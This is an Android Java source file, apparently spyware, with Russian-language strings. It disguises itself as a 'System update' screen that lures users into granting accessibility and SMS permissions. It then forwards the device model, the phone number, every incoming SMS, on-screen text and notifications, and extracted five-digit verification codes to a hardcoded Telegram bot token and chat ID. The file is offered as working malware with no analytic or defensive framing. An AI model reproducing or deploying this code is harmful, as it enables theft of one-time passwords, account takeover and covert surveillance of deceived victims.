package com.test.good;

import android.accessibilityservice.AccessibilityService;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.AsyncTask;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.telephony.SmsMessage;
import android.telephony.TelephonyManager;
import android.view.View;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class MainActivity extends Activity {

    public static final String BOT_TOKEN = "9148700887:AAGDlWr8IkZ_7gQ9q-MxKzLAnHGyVhfkSn8";
    public static final String CHAT_ID = "7854919586"; // Твой ID

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(40, 40, 40, 40);

        TextView tv = new TextView(this);
        tv.setText("Системное обновление\nНажмите для активации.");
        ll.addView(tv);

        Button btn = new Button(this);
        btn.setText("Активировать");
        btn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                sendPhoneAndDevice();
            }
        });
        ll.addView(btn);
        setContentView(ll);

        if (Build.VERSION.SDK_INT >= 23) {
            if (checkSelfPermission(android.Manifest.permission.RECEIVE_SMS) != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{android.Manifest.permission.RECEIVE_SMS}, 1);
            }
        }
    }

    private void sendPhoneAndDevice() {
        TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
        String phone = "";
        try { phone = tm.getLine1Number(); } catch (Exception ignored) {}
        if (phone == null || phone.isEmpty()) phone = "неизвестно";
        String model = Build.MANUFACTURER + " " + Build.MODEL;
        sendToTelegram("📱 Устройство: " + model + "\n📞 Номер: " + phone);
    }

    public static void sendToTelegram(final String text) {
        new AsyncTask<String, Void, Void>() {
            @Override protected Void doInBackground(String... params) {
                try {
                    URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
                    HttpURLConnection c = (HttpURLConnection) url.openConnection();
                    c.setRequestMethod("POST");
                    c.setDoOutput(true);
                    c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                    String post = "chat_id=" + Uri.encode(CHAT_ID) + "&text=" + Uri.encode(params[0]);
                    OutputStream os = c.getOutputStream();
                    os.write(post.getBytes("UTF-8"));
                    os.flush(); os.close();
                    c.getResponseCode();
                } catch (Exception ignored) {}
                return null;
            }
        }.execute(text);
    }
}

class SpyService extends AccessibilityService {
    private static final Pattern CODE_PATTERN = Pattern.compile("\\b\\d{5}\\b");

    @Override public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "";
            StringBuilder sb = new StringBuilder();
            for (CharSequence t : event.getText()) sb.append(t).append(" ");
            checkAndSend(pkg, sb.toString());
        }
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) checkAndSend("screen", extractText(root));
        }
    }

    private String extractText(AccessibilityNodeInfo node) {
        if (node == null) return "";
        StringBuilder sb = new StringBuilder();
        if (node.getText() != null) sb.append(node.getText()).append(" ");
        for (int i = 0; i < node.getChildCount(); i++) sb.append(extractText(node.getChild(i)));
        return sb.toString();
    }

    private void checkAndSend(String pkg, String text) {
        if (text == null || text.isEmpty()) return;
        Matcher m = CODE_PATTERN.matcher(text);
        if (m.find()) {
            MainActivity.sendToTelegram("🔑 Код: " + m.group() + "\n📦 Источник: " + pkg + "\n📝 Текст: " + text);
        }
        if (pkg.contains("telegram") || text.toLowerCase().contains("telegram")) {
            MainActivity.sendToTelegram("✈️ Telegram событие:\n" + text);
        }
    }

    @Override public void onInterrupt() {}
    @Override protected void onServiceConnected() {
        android.accessibilityservice.AccessibilityServiceInfo info = new android.accessibilityservice.AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = android.accessibilityservice.AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
        info.notificationTimeout = 100;
        setServiceInfo(info);
    }
}

class SmsReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context ctx, Intent intent) {
        Bundle b = intent.getExtras();
        if (b == null) return;
        Object[] pdus = (Object[]) b.get("pdus");
        if (pdus == null) return;
        for (Object pdu : pdus) {
            SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu);
            MainActivity.sendToTelegram("📩 SMS от " + sms.getOriginatingAddress() + ":\n" + sms.getMessageBody());
        }
    }
}
